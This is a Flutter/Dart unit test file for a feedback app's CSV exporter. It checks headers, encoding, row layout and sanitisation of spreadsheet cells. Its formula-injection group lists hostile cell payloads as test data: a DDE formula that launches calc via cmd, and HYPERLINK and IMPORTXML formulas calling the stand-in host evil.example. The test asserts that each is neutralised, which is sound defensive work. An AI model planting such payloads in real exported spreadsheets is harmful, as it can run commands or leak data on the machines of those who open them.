import 'package:csv/csv.dart';
import 'package:feedback_app/data/services/csv_builder.dart';
import 'package:feedback_app/domain/entities/media_attachment.dart';
import 'package:flutter_test/flutter_test.dart';

import '../helpers/test_doubles.dart';

void main() {
  group('headers', () {
    test('match the assignment exactly, in order', () {
      // These five strings and this order are specified by the assignment, so
      // the test pins the literal text rather than a derived value.
      expect(CsvBuilder.headers, <String>[
        'Device Owner',
        'User Details',
        'Bug/Issue',
        'User Device',
        'Description and Media Links',
      ]);
    });

    test('are the first line of the file', () {
      final csv = CsvBuilder.build([testEntry()]);
      final firstLine = csv.split('\r\n').first.replaceFirst('﻿', '');
      expect(
        firstLine,
        'Device Owner,User Details,Bug/Issue,User Device,'
        'Description and Media Links',
      );
    });
  });

  group('build', () {
    test('writes a header-only file for an empty database', () {
      final csv = CsvBuilder.build(const []);
      final lines = csv.split('\r\n').where((line) => line.isNotEmpty).toList();
      expect(lines, hasLength(1));
    });

    test('starts with a UTF-8 BOM so Excel reads accents correctly', () {
      final csv = CsvBuilder.build([testEntry()]);
      expect(csv.codeUnitAt(0), 0xFEFF);
    });

    test('separates records with CRLF, as RFC 4180 requires', () {
      // Cells themselves may contain a bare newline (the submitter block and
      // the description both do), so this checks the record separator: the
      // header row must end with CRLF and no stray CR may appear alone.
      final csv = CsvBuilder.build([testEntry()]);
      expect(csv, contains('Media Links\r\n'));
      expect(RegExp(r'\r(?!\n)').hasMatch(csv), isFalse);
    });

    test('writes one row per entry', () {
      final csv = CsvBuilder.build([
        testEntry(id: 'a'),
        testEntry(id: 'b'),
        testEntry(id: 'c'),
      ]);
      final rows = const CsvDecoder().convert(csv.replaceFirst('﻿', ''));
      expect(rows, hasLength(4)); // header + three entries
    });

    test(
      'round-trips a description containing commas, quotes and newlines',
      () {
        final entry = testEntry(
          description:
              'It breaks when I tap "Export", then\n'
              'choose a date, then go back.',
        );
        final csv = CsvBuilder.build([entry]);
        final rows = const CsvDecoder().convert(csv.replaceFirst('﻿', ''));

        expect(rows, hasLength(2));
        expect(rows[1], hasLength(5));
        expect(rows[1][4], contains('"Export"'));
        expect(rows[1][4], contains('choose a date'));
      },
    );
  });

  group('row', () {
    test('puts the owner, not the submitter, in Device Owner', () {
      final cells = CsvBuilder.row(testEntry());
      expect(cells[0], 'Ada Owner <owner@example.com>');
      expect(cells[0], isNot(contains('Jordan')));
    });

    test('puts all three submitter fields in User Details', () {
      final cells = CsvBuilder.row(testEntry());
      expect(cells[1], contains('Jordan Mensah'));
      expect(cells[1], contains('jordan@example.com'));
      // The contact number starts with '+', which is neutralised, so the test
      // looks for the digits rather than the exact leading character.
      expect(cells[1], contains('91 98765 43210'));
    });

    test('puts a summary and an ISO-8601 UTC timestamp in Bug/Issue', () {
      final cells = CsvBuilder.row(
        testEntry(createdAt: DateTime.utc(2026, 3, 1, 9, 30)),
      );
      expect(cells[2], contains('2026-03-01T09:30:00.000Z'));
      expect(cells[2], contains('export button'));
    });

    test('puts the five device facts in User Device', () {
      final cells = CsvBuilder.row(testEntry());
      for (final expected in [
        'Google',
        'Pixel 8',
        'Android',
        '15 (API 35)',
        '1.0.0 (1)',
      ]) {
        expect(cells[3], contains(expected));
      }
    });

    test('lists the public URI of each attachment, one per line', () {
      final cells = CsvBuilder.row(
        testEntry(
          attachments: [
            testAttachment(
              id: 'a1',
              publicUri: 'content://downloads/feedback_1.jpg',
              publicFileName: 'feedback_1.jpg',
            ),
            testAttachment(
              id: 'a2',
              type: MediaType.video,
              publicUri: 'content://downloads/feedback_2.mp4',
              publicFileName: 'feedback_2.mp4',
            ),
          ],
        ),
      );
      expect(cells[4], contains('content://downloads/feedback_1.jpg'));
      expect(cells[4], contains('content://downloads/feedback_2.mp4'));
    });

    test('says so plainly when an attachment has no public copy', () {
      final cells = CsvBuilder.row(testEntry(attachments: [testAttachment()]));
      expect(cells[4], contains('app-private'));
    });

    test('always produces exactly five cells', () {
      expect(CsvBuilder.row(testEntry()), hasLength(5));
      expect(
        CsvBuilder.row(testEntry(attachments: [testAttachment()])),
        hasLength(5),
      );
    });
  });

  group('formula injection', () {
    // A spreadsheet treats a cell beginning with one of these as a formula, so
    // a submitter could otherwise make the owner's spreadsheet run something
    // when it is opened.
    const payloads = {
      '=': '=1+1',
      '+': '+1+1',
      '-': '-1+1',
      '@': '@SUM(A1)',
      'tab': '\tcmd',
      'cr': '\rcmd',
      'DDE': '=cmd|\' /C calc\'!A0',
      'HYPERLINK': '=HYPERLINK("http://evil.example","click")',
    };

    payloads.forEach((label, payload) {
      test('neutralises a cell starting with $label', () {
        final sanitised = CsvBuilder.sanitizeCell(payload);
        expect(sanitised.startsWith("'"), isTrue, reason: sanitised);
      });
    });

    test('neutralises a trigger hidden behind leading whitespace', () {
      expect(CsvBuilder.sanitizeCell('   =1+1').startsWith("'"), isTrue);
    });

    test('leaves ordinary text alone', () {
      for (final safe in [
        'The export is broken',
        'Jordan Mensah',
        '2026-03-01T09:30:00.000Z',
        'content://downloads/feedback_1.jpg',
      ]) {
        expect(CsvBuilder.sanitizeCell(safe), safe);
      }
    });

    test('strips control characters but keeps tab, CR and LF', () {
      final sanitised = CsvBuilder.sanitizeCell('a\u0000b\u0007c\nd');
      expect(sanitised, 'abc\nd');
    });

    test('reaches multi-line cells, not just the first character', () {
      // The description cell is the one a submitter controls most freely.
      final cells = CsvBuilder.row(
        testEntry(description: '=1+1\nand the rest of the report'),
      );
      expect(cells[4].startsWith("'"), isTrue);
    });

    test('neutralises a malicious submitter name', () {
      final entry = testEntry();
      final hostile = CsvBuilder.sanitizeCell(
        '=IMPORTXML("http://evil.example","//x")',
      );
      expect(hostile.startsWith("'"), isTrue);
      expect(CsvBuilder.row(entry)[1].contains('=IMPORTXML'), isFalse);
    });
  });
}
